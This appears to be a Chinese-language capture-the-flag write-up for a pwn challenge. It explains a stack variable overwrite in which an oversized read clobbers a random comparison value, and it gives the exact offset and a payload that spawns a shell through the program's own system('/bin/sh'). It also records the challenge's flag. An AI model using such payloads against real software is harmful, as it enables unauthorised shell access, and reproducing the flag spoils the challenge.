# PWN2（pwn，1 分）

## 结论
`CTF2{783dbf15-27e7-4420-b691-b983a8877fd8}`

得分点：栈变量覆盖——`read` 越界覆盖随机 `gift` 判定变量，绕过比较直达 `system("/bin/sh")`。

## 环境与材料
- 目标：CTF2 靶机（SSL）
- 附件：pwn2.zip → `pwn`（x86-64，PIE 关 / NX 开 / partial RELRO / 无 canary）
- challenge_id：`8466e789-b0a7-46d2-9441-9ca55a2c563e`

## 解题过程
### 1. 信息收集
`init`（0x4007f6）从 `/dev/urandom` 读 4 字节存 `gift@rbp-0x4`。`main`：`read(0, rbp-0xc0, 0xc0)`、`read(0, rbp-0x60, 0x50)`、`scanf("%d",&key)`，`if(gift==key) system("/bin/sh")`。

### 2. 利用
- `buf1` 覆盖 `gift` 偏移 = 0xc0 - 0x4 = 188
- payload 一次性发：`A*188 + p32(0x12345678)`（覆盖 gift）+ `B*80`（buf2）+ `"305419896\n"`（scanf key）
- gift==key → `system("/bin/sh")`

### 3. 取 flag
```
CTF2{783dbf15-27e7-4420-b691-b983a8877fd8}
```

## 失败路线
- 无需泄漏/ROP：利用程序自带 `system` + `/bin/sh`，对 libc 版本无依赖。

## 复现
```bash
python solves/PWN2/exp/remote_host.py
```
